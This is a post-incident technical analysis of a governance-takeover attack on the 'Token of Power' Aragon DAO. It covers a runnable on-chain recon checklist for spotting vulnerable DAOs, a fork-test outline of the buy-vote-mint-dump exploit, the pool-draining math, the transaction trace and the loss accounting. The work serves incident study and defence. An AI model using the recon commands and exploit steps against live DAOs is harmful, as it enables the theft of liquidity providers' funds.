Token of Power — how the target is *found*, and the single transaction

§1 the recon procedure, §2 what it returned for TOP, §3 the fork test, §4 the dump loop and its closed form,
§5 the transaction end-to-end, §6 the two loss figures, §7 provenance.

No attacker tooling was published. §1 is a reconstruction of the method this class of attack requires, written as runnable
commands against public RPC — the procedure, not a claim about his script.

================================================================================
§1  Recon: five questions
================================================================================

**(1) How small is the supply, and where is it?**

    cast call $TOP "totalSupply()(uint256)"                 # 16384
    cast call $TOP "controller()(address)"                  # TokenManager
    cast call $POOL "getBalance(address)(uint256)" $TOP     # how much of the supply sits in the market
    cast call $POOL "getBalance(address)(uint256)" $WETH

A supply of 16,384 with ~91% pooled means the float is the governance threshold. That single pair of calls decides whether the
rest of this document is interesting.

**(2) What does a majority cost? — quote it out of the pool itself**

    # amount of WETH needed to buy `needed` TOP out of a 50/50 pool
    # out = W * x / (T + x)  =>  x = T * out / (W - out)   (+ the 0.3% swap fee)
    python3 - <<'EOF'
    T, W, out = 14_900, 4_600, 8_192.000001        # reserves at the time, and the threshold
    x = T*out/(W-out); print("WETH in:", x, " ~", x/0.997)
    EOF

**(3) Is the vote atomic, and who may open one?**

    cast call $VOTING "supportRequiredPct()(uint256)"    # 50 * 10^16
    cast call $VOTING "minAcceptQuorumPct()(uint256)"
    cast call $VOTING "voteTime()(uint256)"
    # ACL: does the TokenManager hold CREATE_VOTES_ROLE on Voting?
    cast call $ACL "hasPermission(address,address,bytes32,bytes)(bool)" $TOKENMANAGER $VOTING $CREATE_VOTES_ROLE 0x
    # and who holds MINT_ROLE on the TokenManager?
    cast call $ACL "hasPermission(address,address,bytes32,bytes)(bool)" $VOTING $TOKENMANAGER $MINT_ROLE 0x

If `Voting -> TokenManager MINT_ROLE` is true, a vote can print. That is the whole exploit, visible in one call.

**(4) Is there a timelock anywhere in the path?** For Aragon: there is no timelock unless the DAO installed the
`TimeLock`/`DelayedScript` app or a `delay` in the Agent. Check the apps installed on the Kernel:

    cast call $KERNEL "getApp(bytes32)(address,bytes32)" $VOTING_APP_ID
    # and read Voting._canExecute (src.md §2): the first branch executes mid-vote regardless of `voteTime`

**(5) Is there exit liquidity for 10,000,000,000 units of the thing I can print?**

    cast call $POOL "getBalance(address)(uint256)" $WETH
    cast call $POOL "getSpotPrice(address,address)(uint256)" $TOP $WETH
    # and the venue limit that shapes the dump:
    cast call $POOL "MAX_IN_RATIO()(uint256)"    # BONE/2 — you may add at most 50% of the reserve per swap

If the pool's WETH depth exceeds the cost of the majority, the trade is profitable *before* any code is written — and the
amount to mint is not "as much as possible", it is "enough to run the pool dry" (§4).

================================================================================
§2  What the recon returned for TOP

    16,384 total supply, all issued, no cap on future issuance
    ~91% of it in one Balancer V1 pool (TOP/WETH) — the only market
    >50% of total supply = 8,192.000001 TOP   (strict `>` in _isValuePct)
    Voting app: supportRequiredPct = 50%, voteTime irrelevant, no timelock, executes mid-vote
    TokenManager: CREATE_VOTES_ROLE held by TokenManager itself; MINT_ROLE held by Voting
    cost of the majority: ~662.86 WETH, bought from that pool
    prize: the pool's WETH — 944.20 WETH gross

================================================================================
§3  The fork test
================================================================================

    uint256 constant FORK = <block just before 2026-06-09>;

    function setUp() public { vm.createSelectFork(vm.envString("ETH_RPC"), FORK); }

    function testIsTheGovernanceForSale() public {
        uint256 need = top.totalSupply() / 2 + 1;               // 8,192.000001 (wei-scaled)
        uint256 cost = quoteBalancerV1(pool, WETH, TOP, need);  // ~662.86 WETH
        emit log_named_decimal_uint("WETH to own the DAO", cost, 18);
        assertLt(cost, 700e18);
    }

    function testEndToEnd() public {
        // 1. buy 8,192.000001 TOP from the pool with WETH
        // 2. build the evm script: TokenManager.mint(attackerContract, 10_000_000_000e18)
        //    call it *through* TokenManager.forward(script)  -> runs as TokenManager
        //    the script calls Voting.newVote(script2, "x", false, false) -> vote opens
        // 3. voting.vote(id, true, true) as the attacker  -> _canExecute true at >50% of supply
        //                                                 -> _unsafeExecuteVote -> mint
        // 4. loop: pool.swapExactAmountIn(TOP, halfOfReserve, WETH, 0, max) until WETH is dust
        // assertGe(weth.balanceOf(attacker), 940e18);
    }

    function testTheWholeThingIsOneTx() public {
        // vm.prank + one call to the attacker contract's run() == the real transaction
    }

================================================================================
§4  The dump loop and its closed form

Balancer V1, equal weights, ignoring the (small) 0.3% fee: selling `ΔT` into reserves `(T, W)` returns

    ΔW = W · ΔT / (T + ΔT)

`MAX_IN_RATIO` caps `ΔT ≤ T/2`, and the loop asks for exactly `T/2` while it has tokens left. Substituting:

    ΔT = T/2   ⇒   ΔW = W·(T/2)/(3T/2) = W/3

So **each iteration removes exactly one third of the remaining WETH**, and the pool's TOP reserve grows by 1.5× per iteration:

    W_n = W_0 · (2/3)^n          T_n = T_0 · (3/2)^n

Consequences, and this is the part worth teaching:

    n = 12 iterations  →  99% of the WETH gone
    n = 23 iterations  →  99.99% gone
    TOP actually sold by then ≈ T_0 · (1.5^12 − 1) ≈ 14,900 · 127 ≈ 1.9M TOP

**Roughly 0.02% of the 10 billion minted was ever sold.** The other 9.998 billion never touched the pool, because there was
nothing left to buy with it. The mint quantity is not the damage; the *dilution* is the damage (supply ×610,000, price →
~0), and the pool's WETH depth is the actual ceiling on the theft. That is why the mint could be 10B without the attacker
needing 10B of exit liquidity.

(T_0 here is the pool's TOP reserve *after* the attacker's buy, which is why the exact iteration count is not stated in the
public write-ups; DeFiHackLabs' reproduction loops until the WETH side is dust, which is the same thing.)

================================================================================
§5  The transaction, end to end

    tx        0x967aa34c69b7775c718545c7f94d92e965eb5fc553c0f27f6f1a9c65c93ac156
    contract  0x25c68C44A96518294f5B47D758f98309c6729A21
    EOA       0xff8eF7bC455a57e5893232203052Ce0232b39Fa2   (funded from Tornado Cash)

    1  buy      swap 662.86 WETH → 8,192.000001 TOP in the Balancer V1 pool
    2  forward  TokenManager.forward(script)            ← canForward: balanceOf > 0
                  the script calls Voting.newVote(mintScript, "", false, false)
    3  vote     Voting.vote(voteId, true, true)         ← balanceOfAt(snapshot) = 8,192.000001
                  _canExecute: yea = 8,192.000001 > 50% of totalSupply(16,384)  → true, mid-vote
                  → _unsafeExecuteVote → script → TokenManager.mint(attackContract, 10_000_000_000e18)
    4  dump     loop { swapExactAmountIn(TOP, min(balance, reserve/2), WETH, 0, max) }  × ~12–23
                  → 944.20 WETH gross
    5  launder  ~945 ETH → Tornado Cash; also ~945 ETH chunking reported on the way out

One transaction, no oracle, no signature from anyone else, no permission that had to be forged. The only unusual thing in the
receipt is a `mint` of 10 billion units and a thousand-fold increase in the pool's TOP reserve.

================================================================================
§6  Why there are two loss numbers, and which to use

    944.20 WETH leaves the pool            $1.585M (Blockaid) / $1.58M (DefiLlama, Defimon)
      of which ~662.86 WETH is the seed    = the attacker's own capital, sold into the same pool minutes earlier
    net pool loss ≈ 281–282 WETH          ~$472K (BlockSec, Olympix)

Use $1.585M for "value extracted" and ~$472K for "value lost by LPs", and never mix them — the "profit" is the second one.
The gap is entirely an artefact of buying the majority out of the pool you are about to drain, which is only possible because
the majority *was* the pool's inventory.

================================================================================
§7  Provenance

    source-quoted (verbatim)  TokenManager.canForward / forward / mint / issue; Voting._newVote (votingPower = totalSupplyAt) /
                              _canExecute / _vote / _isValuePct; MiniMeToken.generateTokens; BPool.MAX_IN_RATIO (src.md)
    on-chain, reported        total supply 16,384; 8,192.000001; the exploit tx, contract and EOA; the mint of
                              10,000,000,000; 944.20 WETH; ~662.86 WETH seed; ~945 ETH into Tornado; TokenManager 0x3ac18563…
                              and Voting 0xB501d26B… (Blockaid, Cyvers, PeckShield, Defimon, DeFiHackLabs, DefiLlama)
    derived here              the 50%-pool closed form in §4 (W/3 per iteration, 2/3 decay, ~1.9M TOP actually sold),
                              the ~$472K vs $1.585M reconciliation, the cost/prize ratio in audit.md
    NOT claimed               the true reserves at the moment of each iteration (T_0 is inferred, so the iteration count is a
                              range); which AMM curve "would have" been worse or better; who the attacker is — the EOA is
                              Tornado-funded and Tornado-cashed, and no attribution exists
